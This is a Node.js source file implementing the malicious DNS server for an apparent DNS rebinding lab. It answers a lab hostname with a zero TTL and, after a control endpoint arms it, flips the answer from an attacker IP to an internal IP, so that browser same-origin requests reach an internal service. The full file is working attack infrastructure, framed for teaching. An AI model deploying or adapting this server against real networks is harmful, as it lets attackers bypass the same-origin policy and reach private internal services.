'use strict';

/*
 * Malicious authoritative DNS server for the DNS rebinding lab.
 * -----------------------------------------------------------------------------
 * This is the core of the attack. It is authoritative for `rebind.lab` and
 * answers with a TTL of 0, so the client is told never to cache the record.
 *
 * Rebind model: "arm on load" (deterministic and repeatable for a live demo).
 *
 *   - DEFAULT (unarmed): `rebind.lab` -> ATTACKER IP.
 *       So loading/reloading the page always lands on the attacker page.
 *   - The attacker page, once loaded, calls the control endpoint POST /arm.
 *     That records `armedAt = now`.
 *   - For the first REBIND_AFTER seconds after arming  -> ATTACKER IP
 *       (the exploit starts polling the same-origin URL).
 *   - Then for INTERNAL_HOLD seconds                   -> INTERNAL IP
 *       (the "rebind": same-origin fetches now hit the internal service).
 *   - After that it auto-resets to unarmed -> ATTACKER IP, ready for the next
 *     run. Just reload the page to run the demo again.
 *
 * A tiny HTTP control server (port 8053, lab-internal only) exposes /arm,
 * /disarm and /status. The attacker web server calls /arm server-side.
 *
 * Everything that is NOT a lab name is forwarded to a real upstream resolver so
 * the victim container keeps normal connectivity.
 */

const dns2 = require('dns2');
const http = require('http');
const { Packet } = dns2;

const REBIND_HOST = (process.env.REBIND_HOST || 'rebind.lab').toLowerCase();
const ATTACKER_IP = process.env.ATTACKER_IP || '10.88.0.10';
const INTERNAL_IP = process.env.INTERNAL_IP || '10.88.0.20';
const COLLECTOR_IP = process.env.COLLECTOR_IP || '10.88.0.11';
const REBIND_AFTER = parseInt(process.env.REBIND_AFTER_SECONDS || '5', 10);
const INTERNAL_HOLD = parseInt(process.env.INTERNAL_HOLD_SECONDS || '12', 10);
const CONTROL_PORT = parseInt(process.env.CONTROL_PORT || '8053', 10);
const UPSTREAM_DNS = process.env.UPSTREAM_DNS || '1.1.1.1';

// Stable helper names, always resolving to the same container.
const STATIC_RECORDS = {
  'attacker.lab': ATTACKER_IP,
  'internal.lab': INTERNAL_IP,
  'collector.lab': COLLECTOR_IP,
};

// ---- rebind state ------------------------------------------------------------
let armedAt = 0; // epoch seconds when the attacker page armed the rebind

function now() {
  return Date.now() / 1000;
}

function currentPhase() {
  if (!armedAt) return 'ATTACKER';
  const elapsed = now() - armedAt;
  if (elapsed < REBIND_AFTER) return 'ATTACKER';
  if (elapsed < REBIND_AFTER + INTERNAL_HOLD) return 'INTERNAL';
  // window elapsed -> auto-reset, ready for the next run
  armedAt = 0;
  return 'ATTACKER';
}

function log(msg) {
  console.log(`[${new Date().toISOString()}] ${msg}`);
}

// ---- DNS server --------------------------------------------------------------
const upstream = dns2.UDPClient({ dns: UPSTREAM_DNS });

async function forward(name, type) {
  try {
    const result = await upstream(name, type);
    return result.answers || [];
  } catch (err) {
    log(`upstream error for ${name}: ${err.message}`);
    return [];
  }
}

const server = dns2.createServer({
  udp: true,
  handle: async (request, send) => {
    const response = Packet.createResponseFromRequest(request);
    const question = request.questions[0];
    if (!question) return send(response);

    const name = question.name.toLowerCase();
    const type = question.type;

    // Answer AAAA for lab names with NODATA so the browser uses the A record.
    if (type === Packet.TYPE.AAAA && (name === REBIND_HOST || STATIC_RECORDS[name])) {
      return send(response);
    }

    if (name === REBIND_HOST && type === Packet.TYPE.A) {
      const phase = currentPhase();
      const ip = phase === 'ATTACKER' ? ATTACKER_IP : INTERNAL_IP;
      response.answers.push({
        name,
        type: Packet.TYPE.A,
        class: Packet.CLASS.IN,
        ttl: 0, // never cache — essential for rebinding
        address: ip,
      });
      log(`A ${name} -> ${ip}  [phase=${phase}]`);
      return send(response);
    }

    if (STATIC_RECORDS[name] && type === Packet.TYPE.A) {
      response.answers.push({
        name,
        type: Packet.TYPE.A,
        class: Packet.CLASS.IN,
        ttl: 30,
        address: STATIC_RECORDS[name],
      });
      return send(response);
    }

    // Anything else: forward upstream so the victim has normal connectivity.
    response.answers = await forward(question.name, type);
    return send(response);
  },
});

server.on('listening', () => {
  log('Malicious DNS server listening on udp/53');
  log(`  rebind host  : ${REBIND_HOST}`);
  log(`  attacker IP  : ${ATTACKER_IP}`);
  log(`  internal IP  : ${INTERNAL_IP}`);
  log(`  rebind after : ${REBIND_AFTER}s, internal hold : ${INTERNAL_HOLD}s`);
});
server.on('error', (err) => log(`dns error: ${err.message}`));
server.listen({ udp: { port: 53, address: '0.0.0.0', type: 'udp4' } });

// ---- HTTP control server -----------------------------------------------------
http
  .createServer((req, res) => {
    res.setHeader('Access-Control-Allow-Origin', '*');
    if (req.method === 'POST' && req.url === '/arm') {
      armedAt = now();
      log('ARMED — rebind will flip to internal after the delay');
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ armed: true, rebindAfter: REBIND_AFTER }));
    }
    if (req.method === 'POST' && req.url === '/disarm') {
      armedAt = 0;
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ armed: false }));
    }
    res.writeHead(200, { 'content-type': 'application/json' });
    return res.end(
      JSON.stringify({
        phase: currentPhase(),
        armedAt,
        now: now(),
        rebindAfter: REBIND_AFTER,
        internalHold: INTERNAL_HOLD,
      }),
    );
  })
  .listen(CONTROL_PORT, '0.0.0.0', () => log(`control HTTP server on :${CONTROL_PORT}`));
